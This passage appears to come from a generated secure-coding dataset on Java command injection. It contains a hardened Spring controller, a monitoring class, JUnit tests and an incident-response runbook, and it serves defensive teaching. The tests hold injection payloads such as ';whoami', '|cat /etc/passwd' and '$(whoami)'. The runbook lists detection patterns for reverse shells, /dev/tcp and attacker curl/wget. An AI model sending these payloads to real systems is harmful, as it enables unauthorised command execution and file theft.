```

**Updated controller using secure executor**
```java
@RestController
@RequestMapping("/api/tools")
public class SecureToolsController {

    private final SecureCommandExecutor commandExecutor;

    public SecureToolsController(SecureCommandExecutor commandExecutor) {
        this.commandExecutor = commandExecutor;
    }

    @GetMapping("/ping")
    public ResponseEntity<String> pingHost(
        @RequestParam @Pattern(regexp = "^[a-zA-Z0-9.-]+$") String host
    ) {
        try {
            CommandRequest request = new CommandRequest(
                "ping",
                List.of("-c", "4", host)
            );

            CommandResult result = commandExecutor.execute(request);

            if (result.isSuccess()) {
                return ResponseEntity.ok(result.getOutput());
            } else {
                return ResponseEntity.badRequest().body("Ping failed");
            }

        } catch (CommandExecutionException e) {
            return ResponseEntity.internalServerError()
                .body("Error: " + e.getMessage());
        }
    }
}
```

### Tier 3: Production Hardening (30 min)

**Comprehensive command execution monitoring and sandboxing**

```java
// SECURE: Command execution monitoring with security audit trail
package com.example.security;

import io.micrometer.core.instrument.*;
import org.springframework.stereotype.Component;
import java.time.Instant;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

@Component
public class CommandExecutionMonitor {

    private final MeterRegistry meterRegistry;
    private final Counter commandExecutions;
    private final Counter suspiciousCommands;
    private final Timer executionTimer;
    private final Map<String, CommandAuditLog> auditLog;

    public CommandExecutionMonitor(MeterRegistry meterRegistry) {
        this.meterRegistry = meterRegistry;
        this.commandExecutions = Counter.builder("security.command.executions")
            .description("Total command executions")
            .register(meterRegistry);
        this.suspiciousCommands = Counter.builder("security.command.suspicious")
            .description("Suspicious command execution attempts")
            .register(meterRegistry);
        this.executionTimer = Timer.builder("security.command.duration")
            .description("Command execution duration")
            .register(meterRegistry);
        this.auditLog = new ConcurrentHashMap<>();
    }

    public void recordCommandExecution(CommandExecutionEvent event) {
        commandExecutions.increment();

        if (event.isSuspicious()) {
            suspiciousCommands.increment();
            logSecurityEvent(event);
        }

        auditLog.put(event.getId(), new CommandAuditLog(event));
    }

    public void recordCommandCompletion(String eventId, int exitCode, long durationMs) {
        executionTimer.record(durationMs, java.util.concurrent.TimeUnit.MILLISECONDS);

        CommandAuditLog log = auditLog.get(eventId);
        if (log != null) {
            log.setExitCode(exitCode);
            log.setDurationMs(durationMs);
            log.setCompletedAt(Instant.now());
        }
    }

    private void logSecurityEvent(CommandExecutionEvent event) {
        System.err.println(String.format(
            "[SECURITY] Suspicious command execution | User: %s | Command: %s | Args: %s | Reason: %s",
            event.getUsername(),
            event.getCommand(),
            String.join(" ", event.getArguments()),
            event.getSuspiciousReason()
        ));
    }

    public List<CommandAuditLog> getAuditLog(String username) {
        return auditLog.values().stream()
            .filter(log -> log.getUsername().equals(username))
            .sorted(Comparator.comparing(CommandAuditLog::getStartedAt).reversed())
            .toList();
    }

    // Data classes
    public static class CommandExecutionEvent {
        private final String id;
        private final String username;
        private final String command;
        private final List<String> arguments;
        private final boolean suspicious;
        private final String suspiciousReason;
        private final Instant timestamp;

        public CommandExecutionEvent(
            String username,
            String command,
            List<String> arguments,
            boolean suspicious,
            String suspiciousReason
        ) {
            this.id = UUID.randomUUID().toString();
            this.username = username;
            this.command = command;
            this.arguments = arguments;
            this.suspicious = suspicious;
            this.suspiciousReason = suspiciousReason;
            this.timestamp = Instant.now();
        }

        public String getId() { return id; }
        public String getUsername() { return username; }
        public String getCommand() { return command; }
        public List<String> getArguments() { return arguments; }
        public boolean isSuspicious() { return suspicious; }
        public String getSuspiciousReason() { return suspiciousReason; }
        public Instant getTimestamp() { return timestamp; }
    }

    public static class CommandAuditLog {
        private final String username;
        private final String command;
        private final List<String> arguments;
        private final Instant startedAt;
        private int exitCode;
        private long durationMs;
        private Instant completedAt;

        public CommandAuditLog(CommandExecutionEvent event) {
            this.username = event.getUsername();
            this.command = event.getCommand();
            this.arguments = event.getArguments();
            this.startedAt = event.getTimestamp();
        }

        public String getUsername() { return username; }
        public String getCommand() { return command; }
        public Instant getStartedAt() { return startedAt; }

        public void setExitCode(int exitCode) { this.exitCode = exitCode; }
        public void setDurationMs(long durationMs) { this.durationMs = durationMs; }
        public void setCompletedAt(Instant completedAt) { this.completedAt = completedAt; }
    }
}
```

**Tests**
```java
package com.example.security;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;

@SpringBootTest
@AutoConfigureMockMvc
class CommandInjectionProtectionTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    void testCommandInjectionBlocked() throws Exception {
        // Attempt command injection with semicolon
        mockMvc.perform(get("/api/tools/ping")
            .param("host", "8.8.8.8;whoami"))
            .andExpect(status().isBadRequest());
    }

    @Test
    void testShellMetacharactersBlocked() throws Exception {
        mockMvc.perform(get("/api/tools/ping")
            .param("host", "8.8.8.8|cat /etc/passwd"))
            .andExpect(status().isBadRequest());

        mockMvc.perform(get("/api/tools/ping")
            .param("host", "8.8.8.8`whoami`"))
            .andExpect(status().isBadRequest());

        mockMvc.perform(get("/api/tools/ping")
            .param("host", "8.8.8.8$(whoami)"))
            .andExpect(status().isBadRequest());
    }

    @Test
    void testPathTraversalBlocked() throws Exception {
        mockMvc.perform(post("/api/tools/backup")
            .param("directory", "/data/../../etc"))
            .andExpect(status().isBadRequest());
    }

    @Test
    void testLegitimateCommandAllowed() throws Exception {
        mockMvc.perform(get("/api/tools/ping")
            .param("host", "google.com"))
            .andExpect(status().isOk());
    }

    @Test
    void testCommandTimeout() throws Exception {
        // Command that would run forever should timeout
        mockMvc.perform(get("/api/tools/ping")
            .param("host", "example.com")
            .param("count", "999999"))
            .andExpect(status().isInternalServerError())
            .andExpect(content().string(org.hamcrest.Matchers.containsString("timeout")));
    }
}
```

**Incident Response Procedures**

```markdown
# Command Injection Incident Response

## Detection Indicators

**Log Patterns:**
```
[SECURITY] Argument contains invalid characters
[SECURITY] Suspicious command execution
Shell metacharacters detected: ; | & ` $
Path not in allowed directories
```

**System Indicators:**
- Unexpected process executions from web application user
- Reverse shell connections to external IPs
- Unauthorized file access or modifications
- New user accounts or SSH keys added
- Cron jobs installed by web application user

## Immediate Actions (First 15 Minutes)

1. **Identify if exploitation occurred:**
```bash
# Check for suspicious child processes
ps auxf | grep -A 10 "java.*spring"

# Look for reverse shells
netstat -antp | grep ESTABLISHED | grep -E "(4444|5555|8888|1337)"

# Check recent command history
cat /proc/*/cmdline | grep -E "(bash|sh|curl|wget)"
```

2. **Contain the breach:**
```bash
# Block attacker IP
iptables -A INPUT -s <ATTACKER_IP> -j DROP

# Kill suspicious processes
pkill -f "bash -i"
pkill -f "/dev/tcp"

# Disable vulnerable endpoint temporarily
# (restart application with vulnerable endpoints disabled)
```

3. **Assess damage:**
```bash
# Check for backdoor users
grep -E ":/bin/bash$" /etc/passwd | tail -5

# Check for SSH key additions
find /home -name authorized_keys -mmin -60 -ls
find /root -name authorized_keys -mmin -60 -ls

# Check for cron job persistence
crontab -l -u tomcat
ls -la /etc/cron.*/*

# Look for webshells or malicious files
find /opt/app -name "*.sh" -mmin -60 -ls
find /opt/app -name "*.class" -mmin -60 -ls
```

## Investigation (Next 4 Hours)

1. **Analyze attack timeline:**
```bash
# Extract suspicious requests
grep -E "(;|\\||&|`|\\$\\()" /var/log/nginx/access.log > injections.log

# Find successful exploitations (200 status)
grep " 200 " injections.log | awk '{print $1, $7}' | sort | uniq
```

2. **Determine scope:**
```bash
# Check what commands were executed
journalctl -u myapp --since "2 hours ago" | grep -E "(ping|tar|convert)"

# Look for data exfiltration
grep -E "(curl|wget).*attacker" /var/log/nginx/access.log
```

3. **Evidence preservation:**
```bash
# Capture forensics
tar -czf incident_$(date +%Y%m%d_%H%M%S).tar.gz \
  /var/log/nginx/*.log \
  /var/log/myapp/*.log \
  /proc/*/cmdline \
  /proc/*/environ

# Memory dump if process still running
gcore $(pgrep -f "java.*myapp")
```

## Remediation

1. **Remove backdoors:**
```bash
# Remove unauthorized users
userdel -r backdooruser

# Remove unauthorized SSH keys
> ~/.ssh/authorized_keys

# Remove cron jobs
crontab -r -u tomcat
```

2. **Deploy fixes:**
- Implement all Tier 1 fixes (ProcessBuilder with argument arrays)
- Deploy SecureCommandExecutor with allowlisting
- Enable command execution monitoring

3. **Verify remediation:**
```bash
# Test with command injection payloads
curl 'http://localhost:8080/api/tools/ping?host=8.8.8.8;whoami'
# Should return 400 Bad Request
```

## Post-Incident Hardening

1. Implement all Tier 3 monitoring
2. Deploy application sandboxing (AppArmor/SELinux)
3. Implement network egress filtering
4. Enable comprehensive audit logging (auditd)
5. Conduct code review of all Runtime.exec() uses
```
'''

# (Continue with remaining categories in next file due to length)
